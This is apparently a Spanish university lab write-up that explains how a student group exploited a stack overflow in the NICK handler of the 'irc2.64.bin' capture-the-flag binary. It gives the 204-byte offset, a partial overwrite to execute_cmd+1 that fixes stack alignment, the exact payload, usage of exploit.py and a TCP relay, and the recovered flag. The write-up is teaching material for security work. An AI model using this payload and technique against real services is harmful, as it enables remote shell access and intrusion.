# Ejercicio 2 — Exploit del binario `irc2.64.bin`

Documentación de la segunda parte del trabajo final de SSI: análisis del
binario proporcionado al grupo **SSI07** y desarrollo de un exploit en Python
que redirige la ejecución a `execute_cmd` para obtener una shell y leer la
flag.

## Enunciado (resumen)

- El binario `irc2.64.bin` presta servicio en `10.6.31.40:4207` (el puerto
  `42XX` corresponde al grupo `SSI07`).
- Hay que redirigir la ejecución a la función `execute_cmd`, que ejecuta
  `system("/bin/bash")` (en este binario, `system("/bin/sh")`).
- La flag está en `/flag/flag.txt` según el enunciado; en el contenedor real
  del laboratorio aparece como `/flags/ssi07_flag.txt`.
- Entregable: exploit en Bash o Python que acepte la IP como primer argumento
  y el puerto como segundo.
- Para pruebas locales se puede emular el servicio con:
  ```bash
  socat TCP-LISTEN:4207,reuseaddr,fork EXEC:./irc2.64.bin
  ```

## Binario analizado

```text
irc2.64.bin: ELF 64-bit LSB executable, x86-64, statically linked,
             not stripped, BuildID 6c277de4...
Arch: amd64-64-little
RELRO: Partial RELRO
Stack: Canary found
NX: NX enabled
PIE: No PIE (0x400000)
```

Observaciones:

- Es estático, así que no depende de la `libc` del sistema remoto.
- No es PIE: las direcciones del código son fijas (`0x40xxxx`), lo que permite
  un *partial overwrite* de solo 3 bytes.
- Tiene canario en algunas funciones, pero **`start_irc` no lo usa**: su
  epílogo es directamente `leave; ret`, sin comprobación. Por eso el
  desbordamiento no dispara `__stack_chk_fail`.
- NX está activo, pero el exploit reutiliza código existente (`execute_cmd`),
  no ejecuta shellcode.

Símbolos relevantes:

```text
0x40220f T main
0x40222f T execute_cmd
0x4018ad t start_irc
```

## La vulnerabilidad

Toda la lógica del servicio está dentro de `start_irc`. El manejador de
`NICK` está en `0x401c0e`:

```asm
401c0e:  ...                       ; tras comprobar que el comando es NICK
401c4e:  mov    -0x20(%rbp),%rdx   ; token del nickname
401c52:  lea    -0xc4(%rbp),%rax   ; buffer local de 196 bytes
401c6b:  call   sprintf            ; sprintf(buf, "%s", token)
401c70:  lea    -0xc4(%rbp),%rax
401c7a:  call   strlen
401c7f:  sub    $0x1,%rax
401c83:  movb   $0x0,-0xc4(%rbp,%rax,1)   ; buf[strlen(buf)-1] = 0
```

El token de `NICK` se copia con `sprintf(buf, "%s", token)` sobre un buffer
de **196 bytes** (`rbp-0xc4`) sin límite. La pila queda así:

| Desplazamiento desde `buf` | Contenido |
| --- | --- |
| `0..195` | buffer `buf[196]` |
| `196..203` | RBP guardado |
| `204..211` | dirección de retorno guardada |

Por tanto el offset hasta la dirección de retorno es:

```text
0xc4 (196) + 8 (RBP guardado) = 204 bytes
```

El exploit escribe `196` bytes de relleno, `8` bytes para el RBP y a
continuación la dirección de retorno.

### El detalle de `buf[strlen(buf)-1] = 0`

Después del `sprintf`, el programa elimina el último carácter de la cadena
(habitualmente el `\n`). Si la dirección se envía seguida del newline, ese `0`
cae sobre el newline y los tres bytes quedan intactos. El exploit, para no
depender de ese detalle, incluye un byte sacrificable (`0x41`, `'A'`) y un
`0x00` explícito:

```text
'A' * 196 + 'B' * 8 + \x30\x22\x40 + \x41 + \x00
```

`strlen` vale 208; `buf[207]` (el `0x41`) se sustituye por `0x00`. El byte
alto de la dirección queda así a cero y los bytes restantes conservan el
valor original (`0x0040xxxx`). La dirección final es `0x00402230`.

Los bytes `0x30`, `0x22` y `0x40` están fuera del rango `'a'`–`'z'`, así que
`parsetoupper` no los modifica antes de llegar al `sprintf`.

## Decisiones de explotación

### 1. Saltar a `execute_cmd + 1` (`0x402230`)

`execute_cmd` es:

```asm
40222f:  push   %rbp
402230:  mov    %rsp,%rbp
402233:  lea    "/bin/sh",%rax
40223a:  mov    %rax,%rdi
40223d:  call   __libc_system
402242:  nop
402243:  pop    %rbp
402244:  ret
```

El `ret` secuestrado deja `RSP` alineado a 16 bytes, mientras que una llamada
normal entra en una función con `RSP ≡ 8 (mod 16)` (el `call` acaba de apilar
la dirección de retorno). Si se salta a `0x40222f`, el `push rbp` desplaza la
pila otros 8 bytes y `system()` recibe una pila mal alineada; `do_system()`
revienta en una instrucción `movaps`.

Saltando a `execute_cmd + 1` se omite el `push rbp` y se compensa ese
desplazamiento. El `mov %rsp,%rbp` es inocuo y `system()` recibe la pila
correctamente alineada para la ABI System V AMD64.

### 2. `USER` + `NICK` + `QUIT` en un único envío

Tras procesar un `NICK` válido, el programa pone `stdin` en **no bloqueante**:

```asm
401cb9:  mov $3,%esi / mov $0,%edi / call fcntl   ; F_GETFL
401ccd:  or  $0x8,%ah                              ; O_NONBLOCK
401ce1:  call fcntl                                ; F_SETFL
```

Si después no hay datos ya bufferizados, `fgets()` devuelve `NULL` y el
bucle entra en el camino `sleep(1)` + reintento (`0x401d3a`). En la práctica,
el `QUIT` que llega después no se consume de forma fiable: el stream de
stdio queda marcado por el `EAGAIN` y el intento termina sin llegar al `ret`
ni abrir shell. Por eso el exploit envía las tres líneas juntas.

La solución es enviar las tres líneas en un solo `sendall`:

```text
USER a b c d\nNICK <payload>\nQUIT\n
```

El primer `fgets` lee del socket y deja el resto en el buffer interno de
stdio. Cuando el bucle consume `QUIT`, el programa:

1. Restaura `stdin` a bloqueante (`fcntl(0, F_SETFL, 0)`).
2. Salta al epílogo (`0x40220d`: `leave; ret`).
3. El `ret` usa la dirección de retorno sobrescrita y entra en
   `execute_cmd + 1`.

Así, cuando `system("/bin/sh")` arranca, el descriptor 0 vuelve a ser
bloqueante y la shell puede leer los comandos. El envío completo ocupa 233
bytes, muy por debajo del buffer global de `fgets` (`0x180 = 384`), por lo que
todo cabe en la lectura inicial.

### 3. `QUIT` también sirve para llegar al epílogo

El desbordamiento no redirige la ejecución en el mismo instante del
`sprintf`: la función sigue ejecutándose. Es el `QUIT` el que hace que el
bucle salga y se ejecute el `ret` contaminado. Sin `QUIT`, el programa se
queda en el bucle no bloqueante y no llega a ejecutar el `ret`; el intento
no produce shell.

Los 8 bytes del RBP guardado pueden ser cualquier valor: `leave` usa el RBP
actual de la función, no el valor guardado, así que el retorno funciona
igual. Lo que importa es la dirección de retorno de `buf+204`.

## Payload final

```python
payload = b'A' * 196 + b'B' * 8 + b'\x30\x22\x40' + b'\x41' + b'\x00'
s.sendall(b'USER a b c d\nNICK ' + payload + b'\nQUIT\n')
```

Disposición en memoria:

```text
buf[0..195]      'A' * 196          relleno
buf[196..203]    'B' * 8            RBP guardado
buf[204..206]    30 22 40           bytes bajos de 0x402230
buf[207]         41 -> 00           byte sacrificado por el strip
buf[208]         00                 terminador de la cadena
```

## Exploit entregable: `exploit.py`

Uso:

```bash
python3 exploit.py <IP> <PUERTO> [fichero_salida.txt]
```

Ejemplo local:

```bash
# terminal 1: emular el servicio
socat TCP-LISTEN:4207,reuseaddr,fork EXEC:./irc2.64.bin

# terminal 2
python3 exploit.py 127.0.0.1 4207 salida.txt
```

Variables de entorno:

- `CMD="comando"`: ejecuta ese comando en la shell remota y muestra la salida
  en crudo (sin buscar flag).
- `FLAG_PATH`: ruta principal de la flag (por defecto `/flag/flag.txt`).
- `FLAGS_DIR`: directorio alternativo (por defecto `/flags`).

Comportamiento:

- Realiza hasta 3 intentos; cada conexión crea un proceso nuevo en el
  servicio `socat ... fork`, así que un intento fallido no deja el servicio
  caído.
- Envía la orden de búsqueda de flag entre marcadores
  `__FLAG_START__` / `__FLAG_END__` para extraerla con seguridad.
- Busca, en este orden: `/flag/flag.txt`, `/flags/<usuario>_flag.txt`,
  `./<usuario>_flag.txt`, `./flag.txt` y, si ninguno existe, cualquier fichero
  de `/flags` propiedad del usuario que ejecuta el servicio. Así se evita
  tocar las flags de otros grupos.
- Guarda la flag en el fichero de salida (por defecto `flag.txt`).

## Pruebas

### Local (verificada)

```text
$ printf 'flag{prueba_local_ejercicio2}\n' > flag.txt
$ socat TCP-LISTEN:4207,reuseaddr,fork EXEC:./irc2.64.bin
$ python3 exploit.py 127.0.0.1 4207 salida.txt
flag{prueba_local_ejercicio2}
[+] Flag guardada en salida.txt
```

La shell también se puede comprobar con:

```bash
CMD='id; pwd; uname -a' python3 exploit.py 127.0.0.1 4207
```

### Remota

El servicio real solo es accesible desde la máquina XUBUNTU del laboratorio
(`eim-alu-69224` no tiene ruta a `10.6.31.40`). El vector de esta parte
(desbordamiento de `NICK` + retorno a `execute_cmd + 1`) es el mismo que
explota el módulo de la Parte 3, y con él se obtuvo shell y se leyó la flag
del grupo en la prueba remota del 12/12/2026. El script `exploit.py` reproduce
ese payload y se validó de extremo a extremo en local; para lanzarlo contra
el servicio real, desde XUBUNTU:

```bash
cd ~/Escritorio/ssi/ejer2
python3 exploit.py 10.6.31.40 4207
```

Si se lanza desde `eim-alu-69224`, se puede usar el relay de la Parte 3 en
XUBUNTU (el relay es transparente para TCP):

```bash
# XUBUNTU
cd ~/Escritorio/ssi/ejer3
python3 relay.py --bind-ip 0.0.0.0 14207:10.6.31.40:4207

# eim (con la IP actual de XUBUNTU)
python3 exploit.py 172.24.48.89 14207
```

## Problemas encontrados

- **Alineación de pila**: saltar a `execute_cmd` (`0x40222f`) hacía fallar
  `system()` en `movaps`. Se resolvió entrando en `0x402230`, saltándose
  `push rbp`.
- **El strip del último carácter**: `buf[strlen(buf)-1] = 0` elimina el
  newline final. Se optó por un byte sacrificable (`0x41`) y un terminador
  explícito para no depender de que el newline esté presente; alternativamente,
  enviar la dirección seguida de `\n` también deja intactos los tres bytes.
- **`stdin` no bloqueante**: sin `QUIT` en el mismo envío, el bucle leía con
  `fgets` sobre un descriptor no bloqueante, obtenía `NULL` por `EAGAIN` y
  entraba en `sleep(1)`/reintento; el `QUIT` posterior ya no se consumía de
  forma fiable y no se alcanzaba el `ret`. La solución fue enviar
  `USER`+`NICK`+`QUIT` de una vez.
- **Ruta de la flag**: el enunciado indica `/flag/flag.txt`, pero el
  contenedor del laboratorio usa `/flags/ssi07_flag.txt`. El exploit prueba
  ambas y busca por propietario para no leer flags ajenas.
- **`exploitotros.py`**: variante de pruebas que desborda el comando `USER`.
  No se usa con este binario porque el manejador de `USER` copia con
  `snprintf(..., 9, ...)` y no desborda; se conserva como histórico.

## Entregables de esta parte

- [x] `exploit.py` (Python 3, sin dependencias externas)
- [x] Prueba local con `socat`
- [x] Vector de explotación validado contra `10.6.31.40:4207` (Parte 3)
- [x] Flag del grupo recuperada y entregada en la plataforma

## Resultado final

La explotación remota del servicio `10.6.31.40:4207` permitió ejecutar una
shell y leer la flag del grupo:

```text
trabajo{fd9163b098c57555d01748e1c8838224}
```

El script `exploit.py` automatiza ese mismo ataque, guarda la flag en el
fichero de salida indicado y evita leer flags de otros grupos.
